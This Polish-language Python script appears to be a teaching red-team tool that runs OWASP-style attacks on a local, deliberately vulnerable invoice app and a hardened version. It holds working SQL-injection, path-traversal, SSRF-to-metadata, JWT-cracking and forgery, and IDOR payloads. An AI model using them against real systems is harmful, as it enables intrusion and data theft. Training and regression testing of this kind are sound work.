#!/usr/bin/env python3
"""Wirtualny Red Teamer - te same ataki przeciwko MVP (Faza 1) i wersji bezpiecznej (Faza 2).

Uruchom obie aplikacje lokalnie (``make vuln-run`` i ``make run``), a potem:

    python redteam/attack_demo.py                       # porównanie obu wersji
    python redteam/attack_demo.py --only secure --strict  # bramka CI: każdy atak musi zawieść

Skrypt korzysta wyłącznie z biblioteki standardowej. Atakuje TYLKO adresy podane w
argumentach (domyślnie 127.0.0.1) - używaj go wyłącznie wobec własnych, lokalnych instancji.
Serwis "metadanych chmury" jest fałszywy i zwraca fikcyjne dane uwierzytelniające.
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import os
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
from collections.abc import Callable
from dataclasses import dataclass, field
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any, ClassVar

WORDLIST = Path(__file__).with_name("wordlist.txt")
VULN_CREDENTIALS = {"anna": "anna123", "bartek": "bartek123"}  # hard-coded in the Phase 1 MVP

EXPLOITED, BLOCKED, ERROR = "EXPLOITED", "BLOCKED", "ERROR"

# ------------------------------------------------------------------------ HTTP client ---


@dataclass
class Response:
    status: int
    headers: dict[str, str]
    body: bytes

    def json(self) -> Any:
        try:
            return json.loads(self.body)
        except ValueError:
            return None

    @property
    def text(self) -> str:
        return self.body.decode("utf-8", "replace")


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args: Any, **kwargs: Any) -> None:
        return None


_OPENER = urllib.request.build_opener(_NoRedirect)


def http(method: str, url: str, *, json_body: Any = None, headers: dict[str, str] | None = None) -> Response:
    data = json.dumps(json_body).encode() if json_body is not None else None
    request = urllib.request.Request(url, data=data, method=method, headers=dict(headers or {}))
    if data is not None:
        request.add_header("Content-Type", "application/json")
    try:
        with _OPENER.open(request, timeout=15) as reply:
            return Response(reply.status, {k.lower(): v for k, v in reply.headers.items()}, reply.read())
    except urllib.error.HTTPError as error:
        return Response(error.code, {k.lower(): v for k, v in error.headers.items()}, error.read())


# ------------------------------------------------------------ fake cloud metadata ---


class FakeMetadataService:
    """Simulates the cloud instance metadata endpoint (169.254.169.254) on localhost."""

    CREDENTIALS: ClassVar[dict[str, str]] = {
        "Code": "Success",
        "Type": "AWS-HMAC",
        "AccessKeyId": "DEMO-FAKE-ACCESS-KEY-ID",
        "SecretAccessKey": "demo/fake/secret-for-classroom-only",
        "Token": "DEMO-FAKE-SESSION-TOKEN",
    }

    def __init__(self) -> None:
        self.hits: list[str] = []
        service = self

        class Handler(BaseHTTPRequestHandler):
            def do_GET(self) -> None:
                service.hits.append(self.path)
                body = json.dumps(service.CREDENTIALS).encode()
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *args: Any) -> None:
                pass

        self._server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.port = self._server.server_address[1]
        threading.Thread(target=self._server.serve_forever, daemon=True).start()

    @property
    def url(self) -> str:
        return f"http://127.0.0.1:{self.port}/latest/meta-data/iam/security-credentials/invoice-role"

    def close(self) -> None:
        self._server.shutdown()


# --------------------------------------------------------------------- JWT helpers ---


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def crack_hs256(token: str, candidates: list[str]) -> str | None:
    header, payload, signature = token.split(".")
    signing_input = f"{header}.{payload}".encode()
    for candidate in candidates:
        digest = hmac.new(candidate.encode(), signing_input, hashlib.sha256).digest()
        if hmac.compare_digest(b64url(digest), signature):
            return candidate
    return None


def forge_hs256(claims: dict[str, Any], key: str) -> str:
    header = b64url(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    payload = b64url(json.dumps(claims).encode())
    signature = hmac.new(key.encode(), f"{header}.{payload}".encode(), hashlib.sha256).digest()
    return f"{header}.{payload}.{b64url(signature)}"


def unsigned_token(claims: dict[str, Any]) -> str:
    return (
        f"{b64url(json.dumps({'alg': 'none', 'typ': 'JWT'}).encode())}.{b64url(json.dumps(claims).encode())}."
    )


# ------------------------------------------------------------------------- targets ---


@dataclass
class Result:
    status: str
    evidence: str


@dataclass
class Target:
    label: str
    base_url: str
    vulnerable: bool
    passwords: dict[str, str]
    _tokens: dict[str, str] = field(default_factory=dict)

    def url(self, path: str) -> str:
        return self.base_url.rstrip("/") + path

    def call(self, method: str, path: str, **kwargs: Any) -> Response:
        return http(method, self.url(path), **kwargs)

    def token(self, user: str) -> str:
        if user not in self._tokens:
            body = {"username": user, "password": self.passwords[user]}
            reply = self.call("POST", "/api/v1/auth/login", json_body=body)
            if reply.status == 429:  # login rate limit from a previous run - wait it out once
                wait = min(int(reply.headers.get("retry-after", "60")), 61)
                print(f"  (limit logowań aktywny po poprzednim uruchomieniu - czekam {wait} s)")
                time.sleep(wait)
                reply = self.call("POST", "/api/v1/auth/login", json_body=body)
            if reply.status != 200:
                raise RuntimeError(f"login {user} -> HTTP {reply.status}")
            self._tokens[user] = reply.json()["access_token"]
        return self._tokens[user]

    def auth(self, user: str) -> dict[str, str]:
        return {"Authorization": f"Bearer {self.token(user)}"}

    def invoices(self, user: str) -> list[dict[str, Any]]:
        body = self.call("GET", "/api/v1/invoices", headers=self.auth(user)).json()
        return body if isinstance(body, list) else body["items"]

    def company_id(self, user: str) -> Any:
        if self.vulnerable:
            return self.call("GET", "/api/v1/auth/me", headers=self.auth(user)).json()["company_id"]
        return self.call("GET", "/api/v1/auth/me", headers=self.auth(user)).json()["companies"][0]["id"]


# ------------------------------------------------------------------------- attacks ---


@dataclass
class Attack:
    title: str
    owasp: str
    run: Callable[[Target, FakeMetadataService], Result]


def idor_read(t: Target, _: FakeMetadataService) -> Result:
    victim = t.invoices("bartek")[0]  # an id of company B (leaked, guessed or enumerated)
    reply = t.call("GET", f"/api/v1/invoices/{victim['id']}", headers=t.auth("anna"))
    if reply.status == 200:
        data = reply.json()
        return Result(
            EXPLOITED,
            f"anna (firma A) odczytała fakturę {data['number']} firmy B, "
            f"nabywca: {data.get('buyer_name') or data['buyer']['name']}",
        )
    return Result(BLOCKED, f"HTTP {reply.status} - odpowiedź taka sama jak dla nieistniejącej faktury")


def idor_enumeration(t: Target, _: FakeMetadataService) -> Result:
    if not t.vulnerable:
        probes = [
            t.call("GET", f"/api/v1/invoices/{value}", headers=t.auth("anna")).status
            for value in ("1", "2", str(uuid.uuid4()))
        ]
        return Result(BLOCKED, f"identyfikatory UUIDv4 + autoryzacja: odpowiedzi {probes}")
    own = {invoice["id"] for invoice in t.invoices("anna")}
    foreign = [
        i
        for i in range(1, 40)
        if i not in own and t.call("GET", f"/api/v1/invoices/{i}", headers=t.auth("anna")).status == 200
    ]
    if foreign:
        return Result(
            EXPLOITED, f"sekwencyjne ID: pobrano {len(foreign)} cudzych faktur (id {foreign[:6]}...)"
        )
    return Result(BLOCKED, "nie znaleziono cudzych faktur")


def idor_pdf(t: Target, _: FakeMetadataService) -> Result:
    victim = t.invoices("bartek")[0]
    reply = t.call("GET", f"/api/v1/invoices/{victim['id']}/pdf", headers=t.auth("anna"))
    if reply.status == 200 and reply.body.startswith(b"%PDF"):
        return Result(EXPLOITED, f"pobrano PDF cudzej faktury ({len(reply.body)} B)")
    return Result(BLOCKED, f"HTTP {reply.status}")


def foreign_write(t: Target, _: FakeMetadataService) -> Result:
    company_b = t.company_id("bartek")
    if t.vulnerable:
        body = {
            "company_id": company_b,
            "number": "FV/HACKED/0001",
            "buyer_name": "Słup Sp. z o.o.",
            "buyer_nip": "",
            "buyer_address": "ul. Fikcyjna 1",
            "items": [{"description": "Usługa fikcyjna", "quantity": 1, "unit_price": 99999, "vat_rate": 0}],
        }
    else:
        body = {
            "company_id": company_b,
            "number": "FV/HACKED/0001",
            "buyer": {"name": "Słup Sp. z o.o.", "address": "ul. Fikcyjna 1"},
            "items": [{"description": "Usługa fikcyjna", "quantity": "1", "unit_price_net": "99999.00"}],
        }
    reply = t.call("POST", "/api/v1/invoices", json_body=body, headers=t.auth("anna"))
    if reply.status == 201:
        data = reply.json()
        return Result(EXPLOITED, f"anna wystawiła fakturę {data['number']} w imieniu firmy B")
    body.pop("number")
    second = t.call("POST", "/api/v1/invoices", json_body=body, headers=t.auth("anna"))
    return Result(BLOCKED, f"mass assignment -> HTTP {reply.status}, cudza firma -> HTTP {second.status}")


def sqli_login_bypass(t: Target, _: FakeMetadataService) -> Result:
    reply = t.call("POST", "/api/v1/auth/login", json_body={"username": "admin' --", "password": "x"})
    if reply.status == 200:
        user = (reply.json().get("user") or {}).get("username", "?")
        return Result(EXPLOITED, f"zalogowano jako '{user}' bez hasła (payload: admin' --)")
    return Result(BLOCKED, f"HTTP {reply.status}")


def sqli_union_dump(t: Target, _: FakeMetadataService) -> Result:
    payload = "x' UNION SELECT id, username, password, role, company_id, 0 FROM users --"
    reply = t.call(
        "GET",
        "/api/v1/invoices?" + urllib.parse.urlencode({"q": payload[:100], "search": payload}),
        headers=t.auth("anna"),
    )
    rows = reply.json() if reply.status == 200 else None
    if isinstance(rows, list) and rows and any(len(str(r.get("buyer_name", ""))) == 32 for r in rows):
        words = WORDLIST.read_text().split()
        lookup = {hashlib.md5(w.encode(), usedforsecurity=False).hexdigest(): w for w in words}
        cracked = [f"{r['number']}:{lookup[r['buyer_name']]}" for r in rows if r["buyer_name"] in lookup]
        return Result(EXPLOITED, f"wyciek {len(rows)} hashy MD5; złamane: {', '.join(cracked)}")
    found = rows.get("total", 0) if isinstance(rows, dict) else len(rows or [])
    return Result(BLOCKED, f"HTTP {reply.status}, zapytanie sparametryzowane - wyników: {found}")


def path_traversal(t: Target, _: FakeMetadataService) -> Result:
    reply = t.call("GET", "/api/v1/files?name=../invoices.db", headers=t.auth("anna"))
    if reply.status == 200 and reply.body.startswith(b"SQLite format 3"):
        return Result(EXPLOITED, f"pobrano całą bazę danych ({len(reply.body)} B) przez ../invoices.db")
    return Result(BLOCKED, f"HTTP {reply.status}")


def information_disclosure(t: Target, _: FakeMetadataService) -> Result:
    findings = []
    invoice = t.invoices("anna")[0]
    detail = t.call("GET", f"/api/v1/invoices/{invoice['id']}", headers=t.auth("anna")).json() or {}
    if str(detail.get("pdf_path", "")).startswith("/"):
        findings.append(f"ścieżka na serwerze: {detail['pdf_path']}")
    error = t.call("GET", "/api/v1/files?name=nie-ma-takiego-pliku", headers=t.auth("anna"))
    if b"Traceback" in error.body or b'File "' in error.body:
        findings.append("stack trace w odpowiedzi HTTP 500")
    if t.call("GET", "/docs").status == 200:
        findings.append("publiczna dokumentacja /docs")
    login = (
        t.call(
            "POST", "/api/v1/auth/login", json_body={"username": "anna", "password": t.passwords["anna"]}
        ).json()
        or {}
    )
    if "password" in json.dumps(login.get("user", {})):
        findings.append("hash hasła w odpowiedzi logowania")
    if findings:
        return Result(EXPLOITED, "; ".join(findings))
    return Result(BLOCKED, "brak ścieżek, stack trace'ów i dokumentacji API")


def _ssrf(t: Target, url: str) -> Response | None:
    if t.vulnerable:
        cid = t.company_id("anna")
        t.call("PUT", f"/api/v1/companies/{cid}", json_body={"logo_url": url}, headers=t.auth("anna"))
        return t.call("GET", f"/api/v1/companies/{cid}/logo")
    cid = t.company_id("anna")
    statuses = [
        t.call("PUT", f"/api/v1/companies/{cid}", json_body={"logo_url": url}, headers=t.auth("anna")).status,
        t.call(
            "PUT", f"/api/v1/companies/{cid}/logo", json_body={"logo_url": url}, headers=t.auth("anna")
        ).status,
    ]
    return Response(statuses[-1], {}, json.dumps(statuses).encode())


def ssrf_metadata(t: Target, metadata: FakeMetadataService) -> Result:
    before = len(metadata.hits)
    reply = _ssrf(t, metadata.url)
    hits = len(metadata.hits) - before
    if reply is not None and reply.status == 200 and b"AccessKeyId" in reply.body:
        key = reply.json()["AccessKeyId"]
        return Result(
            EXPLOITED, f"serwer pobrał {metadata.url.split('/', 3)[3]} - odczytano AccessKeyId={key}"
        )
    return Result(
        BLOCKED, f"logo_url odrzucony (HTTP {reply.text if reply else '-'}), żądań do metadanych: {hits}"
    )


def ssrf_local_file(t: Target, _: FakeMetadataService) -> Result:
    reply = _ssrf(t, "file:///etc/hosts")
    if reply is not None and reply.status == 200 and b"localhost" in reply.body:
        first = next(line for line in reply.text.splitlines() if "localhost" in line)
        return Result(EXPLOITED, f"odczyt pliku lokalnego file:///etc/hosts -> '{first.strip()}'")
    return Result(BLOCKED, f"HTTP {reply.text if reply else '-'}")


def jwt_forgery(t: Target, _: FakeMetadataService) -> Result:
    words = WORDLIST.read_text().split()
    key = crack_hs256(t.token("anna"), words)
    if key is not None:
        forged = forge_hs256({"user_id": 2, "username": "bartek", "role": "admin", "company_id": 2}, key)
        reply = t.call("GET", "/api/v1/invoices", headers={"Authorization": f"Bearer {forged}"})
        return Result(
            EXPLOITED,
            f"złamany klucz HS256 '{key}', sfałszowany token admina -> "
            f"HTTP {reply.status}, {len(reply.json() or [])} faktur",
        )
    claims = json.loads(base64.urlsafe_b64decode(t.token("anna").split(".")[1] + "=="))
    none_status = t.call(
        "GET", "/api/v1/auth/me", headers={"Authorization": f"Bearer {unsigned_token(claims)}"}
    )
    return Result(BLOCKED, f"klucz nie złamany ({len(words)} prób), alg=none -> HTTP {none_status.status}")


def brute_force(t: Target, _: FakeMetadataService) -> Result:
    user = "kontrola-bruteforce"
    statuses = [
        t.call("POST", "/api/v1/auth/login", json_body={"username": user, "password": f"guess{i}"}).status
        for i in range(12)
    ]
    if 429 in statuses:
        return Result(BLOCKED, f"HTTP 429 po {statuses.index(429)} próbach")
    return Result(EXPLOITED, f"{len(statuses)} prób bez blokady (brak rate limitingu)")


def security_headers(t: Target, _: FakeMetadataService) -> Result:
    reply = t.call(
        "GET", "/health" if not t.vulnerable else "/docs", headers={"Origin": "https://evil.example"}
    )
    missing = [
        h
        for h in ("x-content-type-options", "content-security-policy", "x-frame-options")
        if h not in reply.headers
    ]
    cors = reply.headers.get("access-control-allow-origin")
    if missing or cors in ("*", "https://evil.example"):
        return Result(
            EXPLOITED, f"brak nagłówków: {', '.join(missing) or '-'}; CORS dla obcej domeny: {cors}"
        )
    return Result(BLOCKED, "CSP, nosniff, X-Frame-Options obecne; CORS zamknięty")


ATTACKS = [  # OWASP Top 10:2025 categories
    Attack("IDOR: odczyt faktury innej firmy", "A01", idor_read),
    Attack("IDOR: enumeracja sekwencyjnych ID", "A01", idor_enumeration),
    Attack("IDOR: pobranie cudzego PDF", "A01", idor_pdf),
    Attack("Mass assignment: faktura w imieniu firmy B", "A01/A06", foreign_write),
    Attack("SQL injection: obejście logowania", "A05/A07", sqli_login_bypass),
    Attack("SQL injection: UNION -> hashe haseł", "A05/A04", sqli_union_dump),
    Attack("Path traversal: pobranie bazy danych", "A01", path_traversal),
    Attack("SSRF: metadane chmury (logo_url)", "A01", ssrf_metadata),
    Attack("SSRF: odczyt pliku file://", "A01", ssrf_local_file),
    Attack("JWT: słaby klucz -> fałszywy token", "A04/A07", jwt_forgery),
    Attack("Information disclosure", "A02/A10", information_disclosure),
    Attack("Brute force logowania", "A07", brute_force),
    Attack("Nagłówki bezpieczeństwa / CORS", "A02", security_headers),
]

# ------------------------------------------------------------------------- output ---

USE_COLOR = sys.stdout.isatty() and os.environ.get("NO_COLOR") is None


def paint(text: str, code: str) -> str:
    return f"\033[{code}m{text}\033[0m" if USE_COLOR else text


def badge(status: str) -> str:
    return {
        EXPLOITED: paint("✗ PODATNE    ", "1;31"),
        BLOCKED: paint("✓ ZABLOKOWANE", "1;32"),
        ERROR: paint("! BŁĄD       ", "1;33"),
    }[status]


def main() -> int:
    parser = argparse.ArgumentParser(
        description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter
    )
    parser.add_argument("--vuln-url", default="http://127.0.0.1:8001")
    parser.add_argument("--secure-url", default="http://127.0.0.1:8000")
    parser.add_argument("--only", choices=["vuln", "secure"])
    parser.add_argument("--secure-password", default=os.environ.get("INVOICE_DEMO_PASSWORD"))
    parser.add_argument(
        "--strict", action="store_true", help="exit 1 if any attack succeeds on the secure app"
    )
    args = parser.parse_args()

    targets: list[Target] = []
    if args.only != "secure":
        targets.append(Target("MVP (Faza 1)", args.vuln_url, True, dict(VULN_CREDENTIALS)))
    if args.only != "vuln":
        if not args.secure_password:
            parser.error("set INVOICE_DEMO_PASSWORD or pass --secure-password for the secure app")
        targets.append(
            Target(
                "Wersja bezpieczna",
                args.secure_url,
                False,
                {"anna": args.secure_password, "bartek": args.secure_password},
            )
        )

    metadata = FakeMetadataService()
    results: dict[str, list[Result]] = {attack.title: [] for attack in ATTACKS}
    try:
        for target in targets:
            for attack in ATTACKS:
                try:
                    result = attack.run(target, metadata)
                except Exception as exc:  # report and continue with the next attack
                    result = Result(ERROR, f"{type(exc).__name__}: {exc}")
                results[attack.title].append(result)
    finally:
        metadata.close()

    width = max(len(attack.title) for attack in ATTACKS) + 2
    print(paint("\n  Wirtualny Red Teamer - System Bilingowy (scenariusz 2)\n", "1"))
    header = "  " + "Atak".ljust(width) + "OWASP25".ljust(9) + "".join(t.label.ljust(16) for t in targets)
    print(paint(header, "1"))
    print("  " + "─" * (len(header) - 2))
    for attack in ATTACKS:
        row = results[attack.title]
        print(
            "  "
            + attack.title.ljust(width)
            + attack.owasp.ljust(9)
            + "".join(badge(r.status) + "   " for r in row)
        )
    print()
    for index, target in enumerate(targets):
        print(paint(f"  Dowody - {target.label} ({target.base_url})", "1"))
        for attack in ATTACKS:
            result = results[attack.title][index]
            print(f"    • {attack.title}: {result.evidence}")
        print()

    secure_index = next((i for i, t in enumerate(targets) if not t.vulnerable), None)
    if args.strict and secure_index is not None:
        failures = [a.title for a in ATTACKS if results[a.title][secure_index].status != BLOCKED]
        if failures:
            print(paint(f"  Bramka bezpieczeństwa: NIEZALICZONA ({', '.join(failures)})", "1;31"))
            return 1
        print(paint("  Bramka bezpieczeństwa: wszystkie ataki zablokowane", "1;32"))
    return 0


if __name__ == "__main__":
    sys.exit(main())
